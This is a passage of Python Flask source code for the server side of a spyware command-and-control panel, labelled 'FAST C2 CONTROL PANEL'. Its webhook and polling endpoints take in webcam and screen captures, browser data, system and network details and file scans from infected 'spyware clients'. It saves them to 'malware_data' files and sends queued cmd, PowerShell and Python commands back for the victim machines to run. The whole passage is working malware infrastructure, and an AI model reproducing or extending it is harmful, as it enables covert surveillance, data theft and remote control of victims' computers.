        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/api/command_history/<client_id>')
def api_command_history(client_id):
    """Get command history for client - FAST VERSION"""
    if client_id not in command_history:
        return jsonify({"history": []})
    
    # Format history for display (limited for speed)
    history = []
    recent_entries = list(command_history[client_id])[-20:]  # Only last 20 entries
    
    for entry in recent_entries:
        output = entry.get('output', '')
        if len(output) > 1500:
            output = output[:1500] + "\n[... truncated ...]"
        
        history.append({
            "timestamp": format_time(entry.get('timestamp')),
            "command": entry.get('command', ''),
            "status": entry.get('status', 'unknown'),
            "output": output
        })
    
    return jsonify({"history": list(reversed(history))})  # Newest first

@app.route('/api/clear_all', methods=['POST'])
def api_clear_all():
    """Clear all data"""
    client_data.clear()
    command_queues.clear()
    command_history.clear()
    output_history.clear()
    return jsonify({"success": True})

# Fast client communication endpoints
@app.route('/webhook', methods=['POST'])
def webhook():
    """Receive data from spyware client - FAST VERSION"""
    try:
        data = request.get_json()
        if not data:
            return jsonify({"error": "No data"}), 400
        
        machine_id = data.get('metadata', {}).get('machine_id', 'unknown')

        # ========== ADD THIS FILE SAVING CODE ==========
        # Save the data to a file
        import json
        from datetime import datetime
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"malware_data_{machine_id}_{timestamp}.json"
        
        # Create directory if it doesn't exist
        data_dir = "malware_data"
        if not os.path.exists(data_dir):
            os.makedirs(data_dir)
        
        # Save the JSON data
        filepath = os.path.join(data_dir, filename)
        with open(filepath, 'w') as f:
            json.dump(data, f, indent=2, default=str)
        
        print(f"[WEBHOOK] Data saved to: {filepath}")
        # ========== END ADDED CODE ==========
        
        # Initialize client data
        if machine_id not in client_data:
            client_data[machine_id] = deque(maxlen=MAX_CAPTURES)
        
        # Create record FAST
        capture = {
            'timestamp': datetime.now().isoformat(),
            'system_info': data.get('system_info', {})
        }
        
        # Add camera/screen data
        if 'camera' in data:
            capture['camera'] = data['camera']
            capture['camera_timestamp'] = data.get('metadata', {}).get('timestamp')
        
        if 'screen' in data:
            capture['screen'] = data['screen']
            capture['screen_timestamp'] = data.get('metadata', {}).get('timestamp')
        
        # Add command result
        if 'command_result' in data:
            result = data['command_result']
            capture['command_result'] = result
            
            # Add to output history FAST
            if machine_id not in output_history:
                output_history[machine_id] = deque(maxlen=MAX_OUTPUT_HISTORY)
            
            # Add output (truncated)
            if result.get('output'):
                output_text = result['output']
                if len(output_text) > 3000:
                    output_text = output_text[:3000] + "\n[... output truncated ...]"
                
                output_history[machine_id].append({
                    "type": "output",
                    "content": output_text,
                    "timestamp": datetime.now().isoformat()
                })
            
            # Add error if any
            if result.get('error'):
                error_text = result['error']
                if len(error_text) > 800:
                    error_text = error_text[:800] + "..."
                
                output_history[machine_id].append({
                    "type": "error",
                    "content": error_text,
                    "timestamp": datetime.now().isoformat()
                })
            
            # Update command history FAST
            if machine_id in command_history:
                # Find matching pending command (check last few)
                recent_commands = list(command_history[machine_id])[-5:]  # Check last 5
                for cmd in recent_commands:
                    if cmd.get('status') == 'pending':
                        cmd['status'] = 'success' if result.get('success') else 'error'
                        output = result.get('output', '')
                        if len(output) > 1000:
                            output = output[:1000] + "..."
                        cmd['output'] = output
                        cmd['result_received'] = datetime.now().isoformat()
                        break
        
        # Save to client data
        client_data[machine_id].append(capture)
        
        # Check for queued commands
        response = {"status": "success", "received": True}
        if machine_id in command_queues and command_queues[machine_id]:
            command = command_queues[machine_id].pop(0)
            response["command"] = command
        
        return jsonify(response)
        
    except Exception as e:
        print(f"[!] Fast webhook error: {e}")
        return jsonify({"error": str(e)}), 500

def receive_malware_data():
    """Receive data from malware client"""
    try:
        data = request.get_json()
        if not data:
            return jsonify({"error": "No data"}), 400
        
        machine_id = data.get('metadata', {}).get('machine_id', 'unknown')
        
        # Print received data summary
        print(f"\n=== RECEIVED DATA FROM {machine_id} ===")
        print(f"Time: {datetime.now().isoformat()}")
        
        # Check what data was received
        if 'system_info' in data:
            basic_info = data['system_info'].get('basic_info', {})
            print(f"Hostname: {basic_info.get('hostname', 'Unknown')}")
            print(f"OS: {basic_info.get('system', 'Unknown')} {basic_info.get('release', '')}")
        
        if 'browser_data' in data:
            print(f"Browser data collected: Yes")
        
        if 'network_info' in data:
            print(f"Network info collected: Yes")
        
        if 'file_scan' in data:
            print(f"File scan data: Yes")
        
        # Save the data to a file
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"malware_data_{machine_id}_{timestamp}.json"
        
        # Create directory if it doesn't exist
        data_dir = "malware_data"
        if not os.path.exists(data_dir):
            os.makedirs(data_dir)
        
        # Save the JSON data
        filepath = os.path.join(data_dir, filename)
        with open(filepath, 'w') as f:
            json.dump(data, f, indent=2, default=str)
        
        print(f"Data saved to: {filepath}")
        print("=" * 50)
        
        # Send response back to malware
        return jsonify({
            "status": "success",
            "message": "Data received successfully",
            "timestamp": datetime.now().isoformat()
        })
        
    except Exception as e:
        print(f"[!] Error receiving malware data: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/command_result', methods=['POST'])
def command_result():
    """Receive command results"""
    return webhook()

@app.route('/get_command/<client_id>')
def get_command(client_id):
    """Client polls for commands - FAST VERSION"""
    if client_id in command_queues and command_queues[client_id]:
        command = command_queues[client_id].pop(0)
        return jsonify({"command": command})
    
    return jsonify({"command": None})

@app.route('/health')
def health():
    """Health check"""
    return jsonify({
        "status": "alive",
        "timestamp": datetime.now().isoformat()
    })

def format_time(timestamp):
    """Format timestamp - FAST VERSION"""
    if not timestamp:
        return "Never"
    try:
        dt = datetime.fromisoformat(timestamp.replace('Z', '+00:00'))
        now = datetime.now()
        diff = now - dt
        
        if diff.total_seconds() < 10:
            return "Now"
        elif diff.total_seconds() < 60:
            return f"{int(diff.total_seconds())}s ago"
        elif diff.total_seconds() < 3600:
            return f"{int(diff.total_seconds()/60)}m ago"
        else:
            return dt.strftime('%H:%M')
    except:
        return timestamp

if __name__ == '__main__':
    print("="*70)
    print("⚡ FAST C2 CONTROL PANEL")
    print("="*70)
    print("Fixes:")
    print("  1. ✅ Enter key now works (press Enter to execute)")
    print("  2. ✅ Commands execute in parallel with camera/screen")
    print("  3. ✅ Terminal and History tabs are properly scrollable")
    print("  4. ✅ Fast response times (< 1s for commands)")
    print("  5. ✅ Proper thread pool management")
    print("="*70)
    print("Access: http://localhost:5000")
    print("Test with:")
    print("  cmd echo HELLO (press Enter)")
    print("  cmd dir")
    print("  ps Get-Date")
    print("  python print('fast')")
    print("="*70)
    
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)